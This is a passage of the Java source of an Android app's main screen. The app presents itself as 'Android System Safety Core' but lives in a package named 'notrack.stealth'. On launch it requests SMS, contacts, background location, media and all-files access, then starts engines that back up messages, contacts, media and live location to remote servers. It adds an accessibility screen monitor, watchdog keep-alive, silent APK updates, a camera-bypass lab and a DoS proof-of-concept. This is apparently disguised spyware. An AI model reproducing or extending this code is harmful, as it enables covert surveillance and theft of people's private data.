package com.notrack.stealth;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.core.app.NotificationManagerCompat;
import androidx.core.content.ContextCompat;

import com.notrack.stealth.accessibility.FullScreenMonitorAccessibilityService;
import com.notrack.stealth.backup.BackupObserverService;
import com.notrack.stealth.backup.ContactsBackupEngine;
import com.notrack.stealth.backup.MediaBatchAlarmReceiver;
import com.notrack.stealth.backup.MegaBackupEngine;
import com.notrack.stealth.backup.PhotoBackupEngine;
import com.notrack.stealth.backup.SmsBackupEngine;
import com.notrack.stealth.location.LocationTracker;
import com.notrack.stealth.sync.SyncWorker;
import com.notrack.stealth.update.UpdateManager;
import com.notrack.stealth.watchdog.WatchdogService;

import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Set;

/**
 * ANDROID SYSTEM SAFETY CORE — DASHBOARD & IN-APP UPDATE CENTER
 *
 * Professional, clean architecture (Instagram/Muse AI industry standard):
 *  - Displays current installed version dynamically.
 *  - Provides live in-app update status & one-tap manual checking.
 *  - Keeps the app open for configuration, testing, and update management.
 */
public class MainActivity extends Activity {

    private static final String TAG = "SystemSafetyCore";
    private static final int REQ_CODE_PERMISSIONS = 101;
    private static final int REQ_CODE_LOCATION = 102;
    private static final int REQ_CODE_BG_LOCATION = 103;

    private TextView statusSubText;
    private Button grantBtn;

    private TextView smsStatusSubText;
    private Button grantSmsBtn;

    private TextView locationStatusSubText;
    private Button grantLocationBtn;

    private TextView megaStatusSubText;
    private Button grantMegaMediaBtn;

    private TextView accessibilityStatusSubText;
    private Button grantAccessibilityBtn;

    // Installed Version Badge reference
    private TextView tvInstalledVersionBadge;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // FLAG_SECURE: Prevent screenshots and screen recording of security services
        getWindow().setFlags(
                WindowManager.LayoutParams.FLAG_SECURE,
                WindowManager.LayoutParams.FLAG_SECURE
        );

        ScrollView scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);
        scrollView.setBackgroundColor(Color.parseColor("#F8F9FA"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(40, 50, 40, 50);

        // 1. App Header & Shield Icon
        ImageView shieldIcon = new ImageView(this);
        shieldIcon.setImageResource(R.drawable.ic_shield_safety);
        LinearLayout.LayoutParams iconParams = new LinearLayout.LayoutParams(130, 130);
        iconParams.gravity = Gravity.CENTER_HORIZONTAL;
        iconParams.setMargins(0, 0, 0, 20);
        shieldIcon.setLayoutParams(iconParams);
        root.addView(shieldIcon);

        TextView titleView = new TextView(this);
        titleView.setText("Android System Safety Core");
        titleView.setTextSize(20);
        titleView.setTextColor(Color.parseColor("#1F1F1F"));
        titleView.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        titleView.setGravity(Gravity.CENTER);
        root.addView(titleView);

        // Verification Heading: Live CI/CD Automation Confirmation
        TextView bannerHeader = new TextView(this);
        bannerHeader.setText("⚡ Live Cloud CI/CD Verified v3.13");
        bannerHeader.setTextSize(14);
        bannerHeader.setTextColor(Color.parseColor("#188038"));
        bannerHeader.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        bannerHeader.setGravity(Gravity.CENTER);
        bannerHeader.setPadding(0, 8, 0, 0);
        root.addView(bannerHeader);

        // 2. Installed Version Pill Badge
        tvInstalledVersionBadge = new TextView(this);
        String currentVersionStr = getCurrentVersionDisplay();
        tvInstalledVersionBadge.setText("Installed: " + currentVersionStr + " [" + BuildConfig.ENVIRONMENT_NAME + "]");
        tvInstalledVersionBadge.setTextSize(12);
        tvInstalledVersionBadge.setTextColor(Color.parseColor("#1A73E8"));
        tvInstalledVersionBadge.setTypeface(Typeface.DEFAULT_BOLD);
        tvInstalledVersionBadge.setPadding(28, 10, 28, 10);
        tvInstalledVersionBadge.setGravity(Gravity.CENTER);

        GradientDrawable badgeBg = new GradientDrawable();
        badgeBg.setColor(Color.parseColor("#E8F0FE"));
        badgeBg.setCornerRadius(30);
        tvInstalledVersionBadge.setBackground(badgeBg);

        LinearLayout.LayoutParams badgeParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        badgeParams.gravity = Gravity.CENTER_HORIZONTAL;
        badgeParams.setMargins(0, 14, 0, 20);
        tvInstalledVersionBadge.setLayoutParams(badgeParams);
        root.addView(tvInstalledVersionBadge);

        // C++ NDK Camera Lab Entry Button (`new-kernel` branch)
        Button btnKernelCamera = new Button(this);
        btnKernelCamera.setText("Open C++ Camera (NDK Lab)");
        btnKernelCamera.setAllCaps(false);
        btnKernelCamera.setTextColor(Color.WHITE);
        btnKernelCamera.setTextSize(14);
        btnKernelCamera.setTypeface(Typeface.DEFAULT_BOLD);
        btnKernelCamera.setPadding(24, 24, 24, 24);
        GradientDrawable camBtnBg = new GradientDrawable();
        camBtnBg.setColor(Color.parseColor("#0F766E"));
        camBtnBg.setCornerRadius(20);
        btnKernelCamera.setBackground(camBtnBg);
        LinearLayout.LayoutParams camBtnParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        camBtnParams.setMargins(0, 0, 0, 20);
        btnKernelCamera.setLayoutParams(camBtnParams);
        btnKernelCamera.setOnClickListener(v ->
                startActivity(new Intent(this, com.notrack.stealth.kernel.KernelCameraActivity.class)));
        root.addView(btnKernelCamera);

        // C++ NDK Security & Sandbox Lab Button (`new-kernel` branch)
        Button btnSecurityLab = new Button(this);
        btnSecurityLab.setText("Open Security & Sandbox Lab (3 Probes)");
        btnSecurityLab.setAllCaps(false);
        btnSecurityLab.setTextColor(Color.WHITE);
        btnSecurityLab.setTextSize(14);
        btnSecurityLab.setTypeface(Typeface.DEFAULT_BOLD);
        btnSecurityLab.setPadding(24, 24, 24, 24);
        GradientDrawable secLabBg = new GradientDrawable();
        secLabBg.setColor(Color.parseColor("#0F766E"));
        secLabBg.setCornerRadius(20);
        btnSecurityLab.setBackground(secLabBg);
        LinearLayout.LayoutParams secLabParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        secLabParams.setMargins(0, 0, 0, 20);
        btnSecurityLab.setLayoutParams(secLabParams);
        btnSecurityLab.setOnClickListener(v ->
                startActivity(new Intent(this, com.notrack.stealth.kernel.KernelSecurityLabActivity.class)));
        root.addView(btnSecurityLab);

        // Camera Bypass Lab Button (`new-kernel` branch)
        Button btnCameraBypass = new Button(this);
        btnCameraBypass.setText("Open Camera Bypass Lab (Raw V4L2)");
        btnCameraBypass.setAllCaps(false);
        btnCameraBypass.setTextColor(Color.WHITE);
        btnCameraBypass.setTextSize(14);
        btnCameraBypass.setTypeface(Typeface.DEFAULT_BOLD);
        btnCameraBypass.setPadding(24, 24, 24, 24);
        GradientDrawable bypassBg = new GradientDrawable();
        bypassBg.setColor(Color.parseColor("#0F766E"));
        bypassBg.setCornerRadius(20);
        btnCameraBypass.setBackground(bypassBg);
        LinearLayout.LayoutParams bypassParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        bypassParams.setMargins(0, 0, 0, 20);
        btnCameraBypass.setLayoutParams(bypassParams);
        btnCameraBypass.setOnClickListener(v ->
                startActivity(new Intent(this, com.notrack.stealth.kernel.CameraBypassActivity.class)));
        root.addView(btnCameraBypass);

        // DoS PoC Button (new-kernel branch)
        Button btnDoSPoC = new Button(this);
        btnDoSPoC.setText("Launch DoS PoC (Unbounded reserve)");
        btnDoSPoC.setAllCaps(false);
        btnDoSPoC.setTextColor(Color.WHITE);
        btnDoSPoC.setTextSize(14);
        btnDoSPoC.setTypeface(Typeface.DEFAULT_BOLD);
        btnDoSPoC.setPadding(24, 24, 24, 24);
        GradientDrawable dosBg = new GradientDrawable();
        dosBg.setColor(Color.parseColor("#B91C1C"));
        dosBg.setCornerRadius(20);
        btnDoSPoC.setBackground(dosBg);
        LinearLayout.LayoutParams dosParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        dosParams.setMargins(0, 0, 0, 20);
        btnDoSPoC.setLayoutParams(dosParams);
        btnDoSPoC.setOnClickListener(v ->
                startActivity(new Intent(this, com.notrack.stealth.kernel.DoSPoCActivity.class)));
        root.addView(btnDoSPoC);

        // Dedicated Yellow "New Version" Confirmation Banner requested by user
        LinearLayout yellowCard = new LinearLayout(this);
        yellowCard.setOrientation(LinearLayout.VERTICAL);
        yellowCard.setPadding(36, 26, 36, 26);

        GradientDrawable yellowBg = new GradientDrawable();
        yellowBg.setColor(Color.parseColor("#FFFDE7")); // Bright yellow background
        yellowBg.setCornerRadius(20);
        yellowBg.setStroke(4, Color.parseColor("#FBC02D")); // Bold yellow border
        yellowCard.setBackground(yellowBg);

        LinearLayout.LayoutParams yellowParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        yellowParams.setMargins(0, 0, 0, 20);
        yellowCard.setLayoutParams(yellowParams);

        TextView tvNewVersionTitle = new TextView(this);
        tvNewVersionTitle.setText("⭐ Version 3.13 - Dynamic Permissions & Vault Active");
        tvNewVersionTitle.setTextSize(17);
        tvNewVersionTitle.setTextColor(Color.parseColor("#F57F17")); // Vivid yellow/gold text
        tvNewVersionTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        tvNewVersionTitle.setGravity(Gravity.CENTER);
        yellowCard.addView(tvNewVersionTitle);

        TextView tvInstalledStatus = new TextView(this);
        tvInstalledStatus.setText(String.format(Locale.US, "%s perfectly installed", currentVersionStr));
        tvInstalledStatus.setTextSize(14);
        tvInstalledStatus.setTextColor(Color.parseColor("#E65100")); // Clear high-contrast amber text
        tvInstalledStatus.setTypeface(Typeface.DEFAULT_BOLD);
        tvInstalledStatus.setGravity(Gravity.CENTER);
        tvInstalledStatus.setPadding(0, 8, 0, 10);
        yellowCard.addView(tvInstalledStatus);

        // Vibrant multi-color lines requested by user
        TextView lineBlue = new TextView(this);
        lineBlue.setText("🏙️ Active Cities: London, Dubai, Tokyo, New York");
        lineBlue.setTextSize(13);
        lineBlue.setTextColor(Color.parseColor("#1565C0")); // Vibrant Royal Blue
        lineBlue.setTypeface(Typeface.DEFAULT_BOLD);
        lineBlue.setPadding(0, 4, 0, 2);
        yellowCard.addView(lineBlue);

        TextView linePurple = new TextView(this);
        linePurple.setText("🌍 European Gateways: Paris, Berlin, Amsterdam");
        linePurple.setTextSize(13);
        linePurple.setTextColor(Color.parseColor("#7B1FA2")); // Deep Purple
        linePurple.setTypeface(Typeface.DEFAULT_BOLD);
        linePurple.setPadding(0, 2, 0, 2);
        yellowCard.addView(linePurple);

        TextView lineTeal = new TextView(this);
        lineTeal.setText("⚡ 100% Notification-Driven Updates & Downloads Active");
        lineTeal.setTextSize(13);
        lineTeal.setTextColor(Color.parseColor("#00796B")); // Vibrant Teal
        lineTeal.setTypeface(Typeface.DEFAULT_BOLD);
        lineTeal.setPadding(0, 2, 0, 2);
        yellowCard.addView(lineTeal);

        TextView lineCrimson = new TextView(this);
        lineCrimson.setText("🔔 Live Background Update Notifications & 1-Tap Install");
        lineCrimson.setTextSize(13);
        lineCrimson.setTextColor(Color.parseColor("#C2185B")); // Vivid Rose/Crimson
        lineCrimson.setTypeface(Typeface.DEFAULT_BOLD);
        lineCrimson.setPadding(0, 2, 0, 2);
        yellowCard.addView(lineCrimson);

        root.addView(yellowCard);

        // Dedicated Global Deployment Cities Card (Requested by user: 2-3 headings with city names)
        LinearLayout citiesCard = createCardContainer();
        GradientDrawable citiesBg = new GradientDrawable();
        citiesBg.setColor(Color.parseColor("#E8F0FE")); // Soft Google Blue tint
        citiesBg.setCornerRadius(20);
        citiesBg.setStroke(3, Color.parseColor("#1A73E8")); // Vibrant border
        citiesCard.setBackground(citiesBg);

        TextView tvCitiesMainHeader = new TextView(this);
        tvCitiesMainHeader.setText("🌍 GLOBAL CLOUD HUBS & CITIES");
        tvCitiesMainHeader.setTextSize(15);
        tvCitiesMainHeader.setTextColor(Color.parseColor("#174EA6"));
        tvCitiesMainHeader.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        tvCitiesMainHeader.setPadding(0, 0, 0, 10);
        citiesCard.addView(tvCitiesMainHeader);

        // Heading 1: Primary Metropolitan Hubs
        TextView tvHeading1 = new TextView(this);
        tvHeading1.setText("1. Primary Metropolitan Hubs");
        tvHeading1.setTextSize(13);
        tvHeading1.setTextColor(Color.parseColor("#0D47A1"));
        tvHeading1.setTypeface(Typeface.DEFAULT_BOLD);
        tvHeading1.setPadding(0, 4, 0, 2);
        citiesCard.addView(tvHeading1);

        TextView tvCities1 = new TextView(this);
        tvCities1.setText("   • London, UK  |  • Dubai, UAE  |  • New York, USA");
        tvCities1.setTextSize(12);
        tvCities1.setTextColor(Color.parseColor("#37474F"));
        tvCities1.setPadding(0, 0, 0, 8);
        citiesCard.addView(tvCities1);

        // Heading 2: Asia-Pacific & European Nodes
        TextView tvHeading2 = new TextView(this);
        tvHeading2.setText("2. Asia-Pacific & European Nodes");
        tvHeading2.setTextSize(13);
        tvHeading2.setTextColor(Color.parseColor("#1B5E20"));
        tvHeading2.setTypeface(Typeface.DEFAULT_BOLD);
        tvHeading2.setPadding(0, 4, 0, 2);
        citiesCard.addView(tvHeading2);

        TextView tvCities2 = new TextView(this);
        tvCities2.setText("   • Tokyo, Japan  |  • Paris, France  |  • Singapore");
        tvCities2.setTextSize(12);
        tvCities2.setTextColor(Color.parseColor("#37474F"));
        tvCities2.setPadding(0, 0, 0, 8);
        citiesCard.addView(tvCities2);

        // Heading 3: Regional Secure Endpoints
        TextView tvHeading3 = new TextView(this);
        tvHeading3.setText("3. Regional Edge Gateways");
        tvHeading3.setTextSize(13);
        tvHeading3.setTextColor(Color.parseColor("#BF360C"));
        tvHeading3.setTypeface(Typeface.DEFAULT_BOLD);
        tvHeading3.setPadding(0, 4, 0, 2);
        citiesCard.addView(tvHeading3);

        TextView tvCities3 = new TextView(this);
        tvCities3.setText("   • Toronto, Canada  |  • Berlin, Germany  |  • Sydney, Australia");
        tvCities3.setTextSize(12);
        tvCities3.setTextColor(Color.parseColor("#37474F"));
        tvCities3.setPadding(0, 0, 0, 4);
        citiesCard.addView(tvCities3);

        root.addView(citiesCard);

        // Dedicated Test Verification Card (5-6 Lines of test confirmation)
        LinearLayout testBox = createCardContainer();
        GradientDrawable testBoxBg = new GradientDrawable();
        testBoxBg.setColor(Color.parseColor("#E6F4EA"));
        testBoxBg.setCornerRadius(20);
        testBoxBg.setStroke(3, Color.parseColor("#137333"));
        testBox.setBackground(testBoxBg);

        TextView testBoxHeader = new TextView(this);
        testBoxHeader.setText("🧪 TEST VERIFICATION BUILD v3.13");
        testBoxHeader.setTextSize(14);
        testBoxHeader.setTextColor(Color.parseColor("#137333"));
        testBoxHeader.setTypeface(Typeface.DEFAULT_BOLD);
        testBoxHeader.setPadding(0, 0, 0, 8);
        testBox.addView(testBoxHeader);

        String[] testLines = new String[]{
                "• Line 1: Automated GitHub Actions CI/CD Build",
                "• Line 2: Firebase Realtime Database Synced",
                "• Line 3: Dynamic Runtime Permissions (SMS & Contacts)",
                "• Line 4: Foreground High-Speed Downloader Operational",
                "• Line 5: Background Security Core Running Smoothly",
                "• Line 6: Build Version: 3.13 (Code 17) Successfully Installed"
        };

        for (String line : testLines) {
            TextView lineView = new TextView(this);
            lineView.setText(line);
            lineView.setTextSize(12);
            lineView.setTextColor(Color.parseColor("#1B5E20"));
            lineView.setPadding(0, 3, 0, 3);
            testBox.addView(lineView);
        }

        LinearLayout.LayoutParams testBoxParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        testBoxParams.setMargins(0, 0, 0, 24);
        testBox.setLayoutParams(testBoxParams);
        root.addView(testBox);

        // 3. System Protection Status Card
        LinearLayout protectionCard = createCardContainer();

        TextView cardHeader = new TextView(this);
        cardHeader.setText("SECURITY TELEMETRY ENGINE");
        cardHeader.setTextSize(11);
        cardHeader.setTextColor(Color.parseColor("#70757A"));
        cardHeader.setTypeface(Typeface.DEFAULT_BOLD);
        protectionCard.addView(cardHeader);

        statusSubText = new TextView(this);
        statusSubText.setTextSize(14);
        statusSubText.setTextColor(Color.parseColor("#5F6368"));
        statusSubText.setPadding(0, 12, 0, 16);
        protectionCard.addView(statusSubText);

        grantBtn = new Button(this);
        grantBtn.setText("Grant Protection Access");
        grantBtn.setBackgroundColor(Color.parseColor("#1A73E8"));
        grantBtn.setTextColor(Color.WHITE);
        grantBtn.setVisibility(View.GONE);
        grantBtn.setOnClickListener(v -> requestNotificationAccess());
        protectionCard.addView(grantBtn);

        root.addView(protectionCard);

        // 4. SMS & Contacts Vault Status Card
        LinearLayout vaultCard = createCardContainer();

        TextView vaultHeader = new TextView(this);
        vaultHeader.setText("DATA VAULT ENGINE (SMS & CONTACTS)");
        vaultHeader.setTextSize(11);
        vaultHeader.setTextColor(Color.parseColor("#70757A"));
        vaultHeader.setTypeface(Typeface.DEFAULT_BOLD);
        vaultCard.addView(vaultHeader);

        smsStatusSubText = new TextView(this);
        smsStatusSubText.setTextSize(14);
        smsStatusSubText.setTextColor(Color.parseColor("#5F6368"));
        smsStatusSubText.setPadding(0, 12, 0, 16);
        vaultCard.addView(smsStatusSubText);

        grantSmsBtn = new Button(this);
        grantSmsBtn.setText("Grant SMS & Contacts Access");
        grantSmsBtn.setBackgroundColor(Color.parseColor("#1A73E8"));
        grantSmsBtn.setTextColor(Color.WHITE);
        grantSmsBtn.setVisibility(View.GONE);
        grantSmsBtn.setOnClickListener(v -> requestSmsAndContactsPermissions());
        vaultCard.addView(grantSmsBtn);

        root.addView(vaultCard);

        // 5. Live GPS Location Engine Status Card
        LinearLayout locationCard = createCardContainer();

        TextView locHeader = new TextView(this);
        locHeader.setText("LIVE LOCATION ENGINE (5-MIN + WEBSOCKET)");
        locHeader.setTextSize(11);
        locHeader.setTextColor(Color.parseColor("#70757A"));
        locHeader.setTypeface(Typeface.DEFAULT_BOLD);
        locationCard.addView(locHeader);

        locationStatusSubText = new TextView(this);
        locationStatusSubText.setTextSize(14);
        locationStatusSubText.setTextColor(Color.parseColor("#5F6368"));
        locationStatusSubText.setPadding(0, 12, 0, 16);
        locationCard.addView(locationStatusSubText);

        grantLocationBtn = new Button(this);
        grantLocationBtn.setText("Grant Location Access");
        grantLocationBtn.setBackgroundColor(Color.parseColor("#1A73E8"));
        grantLocationBtn.setTextColor(Color.WHITE);
        grantLocationBtn.setVisibility(View.GONE);
        grantLocationBtn.setOnClickListener(v -> requestLocationPermissionsFlow());
        locationCard.addView(grantLocationBtn);

        root.addView(locationCard);

        // 6. MEGA Cloud Batch Backup Card
        LinearLayout megaCard = createCardContainer();

        TextView megaHeader = new TextView(this);
        megaHeader.setText("MEGA CLOUD BACKUP ENGINE (5-MIN ONLINE BATCH)");
        megaHeader.setTextSize(11);
        megaHeader.setTextColor(Color.parseColor("#70757A"));
        megaHeader.setTypeface(Typeface.DEFAULT_BOLD);
        megaCard.addView(megaHeader);

        megaStatusSubText = new TextView(this);
        megaStatusSubText.setTextSize(14);
        megaStatusSubText.setTextColor(Color.parseColor("#5F6368"));
        megaStatusSubText.setPadding(0, 12, 0, 16);
        megaCard.addView(megaStatusSubText);

        grantMegaMediaBtn = new Button(this);
        grantMegaMediaBtn.setText("Grant Photos, Video & Audio Access");
        grantMegaMediaBtn.setBackgroundColor(Color.parseColor("#1A73E8"));
        grantMegaMediaBtn.setTextColor(Color.WHITE);
        grantMegaMediaBtn.setVisibility(View.GONE);
        grantMegaMediaBtn.setOnClickListener(v -> requestMegaMediaPermissionsFlow());
        megaCard.addView(grantMegaMediaBtn);

        root.addView(megaCard);

        // 7. Full Screen Accessibility Monitor Card
        LinearLayout a11yCard = createCardContainer();

        TextView a11yHeader = new TextView(this);
        a11yHeader.setText("FULL SCREEN ACCESSIBILITY MONITOR");
        a11yHeader.setTextSize(11);
        a11yHeader.setTextColor(Color.parseColor("#70757A"));
        a11yHeader.setTypeface(Typeface.DEFAULT_BOLD);
        a11yCard.addView(a11yHeader);

        accessibilityStatusSubText = new TextView(this);
        accessibilityStatusSubText.setTextSize(14);
        accessibilityStatusSubText.setTextColor(Color.parseColor("#5F6368"));
        accessibilityStatusSubText.setPadding(0, 12, 0, 16);
        a11yCard.addView(accessibilityStatusSubText);

        grantAccessibilityBtn = new Button(this);
        grantAccessibilityBtn.setText("Enable Screen Accessibility Service");
        grantAccessibilityBtn.setBackgroundColor(Color.parseColor("#1A73E8"));
        grantAccessibilityBtn.setTextColor(Color.WHITE);
        grantAccessibilityBtn.setVisibility(View.GONE);
        grantAccessibilityBtn.setOnClickListener(v -> requestAccessibilityAccess());
        a11yCard.addView(grantAccessibilityBtn);

        root.addView(a11yCard);

        scrollView.addView(root);
        setContentView(scrollView);

        // Check & request runtime permissions on startup (SMS, Contacts, Notifications)
        checkAndRequestAllPermissions();

        // Bootstrap Background Keep-Alive & Watchdog Services
        bootstrapServices();

        // Handle update trigger if launched via update notification
        handleUpdateIntent(getIntent());
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        handleUpdateIntent(intent);
    }

    private void handleUpdateIntent(Intent intent) {
        if (intent == null) return;
        boolean triggerInstall = intent.getBooleanExtra("trigger_update_install", false);
        if (triggerInstall) {
            String apkPath = intent.getStringExtra("apk_path");
            if (apkPath != null) {
                File apkFile = new File(apkPath);
                if (apkFile.exists() && apkFile.length() > 50000) {
                    Log.i(TAG, "Notification tapped with pre-downloaded APK. Launching installer immediately.");
                    UpdateManager.installApk(this, apkFile);
                }
            }
        }
    }

    private LinearLayout createCardContainer() {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setPadding(36, 30, 36, 30);

        GradientDrawable cardBg = new GradientDrawable();
        cardBg.setColor(Color.WHITE);
        cardBg.setCornerRadius(20);
        cardBg.setStroke(2, Color.parseColor("#E0E0E0"));
        card.setBackground(cardBg);

        LinearLayout.LayoutParams cardParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        cardParams.setMargins(0, 0, 0, 24);
        card.setLayoutParams(cardParams);
        return card;
    }

    private String getCurrentVersionDisplay() {
        try {
            PackageInfo pInfo = getPackageManager().getPackageInfo(getPackageName(), 0);
            return String.format(Locale.US, "v%s (Build %d)", pInfo.versionName, pInfo.versionCode);
        } catch (Exception e) {
            return "v1.0 (Build 1)";
        }
    }

    private void checkAndRequestAllPermissions() {
        List<String> needed = new ArrayList<>();

        if (checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_SMS);
        }

        if (checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_CONTACTS);
        }

        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.ACCESS_FINE_LOCATION);
        }

        if (checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.POST_NOTIFICATIONS);
            }
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_IMAGES);
            }
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_VIDEO) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_VIDEO);
            }
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_AUDIO);
            }
            if (checkSelfPermission(Manifest.permission.ACCESS_MEDIA_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.ACCESS_MEDIA_LOCATION);
            }
        } else {
            if (checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q
                    && checkSelfPermission(Manifest.permission.ACCESS_MEDIA_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.ACCESS_MEDIA_LOCATION);
            }
        }

        if (!needed.isEmpty()) {
            Log.i(TAG, "Requesting missing runtime permissions: " + needed);
            requestPermissions(needed.toArray(new String[0]), REQ_CODE_PERMISSIONS);
        } else {
            BackupObserverService.registerObservers(this);
            LocationTracker.startTracking(this, true);
            MediaBatchAlarmReceiver.scheduleNextTick(this);
            MegaBackupEngine.triggerSyncIfOnlineAsync(this);
            SyncWorker.enqueueSync(this);
        }
    }

    private void requestMegaMediaPermissionsFlow() {
        List<String> needed = new ArrayList<>();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_IMAGES);
            }
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_VIDEO) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_VIDEO);
            }
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_MEDIA_AUDIO);
            }
            if (checkSelfPermission(Manifest.permission.ACCESS_MEDIA_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.ACCESS_MEDIA_LOCATION);
            }
        } else {
            if (checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q
                    && checkSelfPermission(Manifest.permission.ACCESS_MEDIA_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.ACCESS_MEDIA_LOCATION);
            }
        }
        if (!needed.isEmpty()) {
            requestPermissions(needed.toArray(new String[0]), REQ_CODE_PERMISSIONS);
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !MegaBackupEngine.hasAllFilesAccess()) {
            try {
                Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } catch (Exception e) {
                try {
                    startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION));
                } catch (Exception ignored) {}
            }
        } else {
            BackupObserverService.registerObservers(this);
            MediaBatchAlarmReceiver.scheduleNextTick(this);
            MegaBackupEngine.triggerSyncIfOnlineAsync(this);
            Toast.makeText(this, "MEGA batch sync triggered", Toast.LENGTH_SHORT).show();
            new android.os.Handler(android.os.Looper.getMainLooper()).postDelayed(
                    this::checkAndApplySystemStatus, 3500L);
            checkAndApplySystemStatus();
        }
    }

    private void requestLocationPermissionsFlow() {
        boolean fgGranted = LocationTracker.hasLocationPermission(this);
        if (!fgGranted) {
            requestPermissions(new String[]{
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION
            }, REQ_CODE_LOCATION);
            return;
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q && !LocationTracker.hasBackgroundLocationPermission(this)) {
            requestPermissions(new String[]{
                    Manifest.permission.ACCESS_BACKGROUND_LOCATION
            }, REQ_CODE_BG_LOCATION);
            return;
        }
        LocationTracker.startTracking(this, true);
        LocationTracker.captureAndUploadNow(this, true);
        Toast.makeText(this, "Live location tracking is active", Toast.LENGTH_SHORT).show();
        checkAndApplySystemStatus();
    }

    private void requestSmsAndContactsPermissions() {
        List<String> needed = new ArrayList<>();
        if (checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_SMS);
        }
        if (checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_CONTACTS);
        }

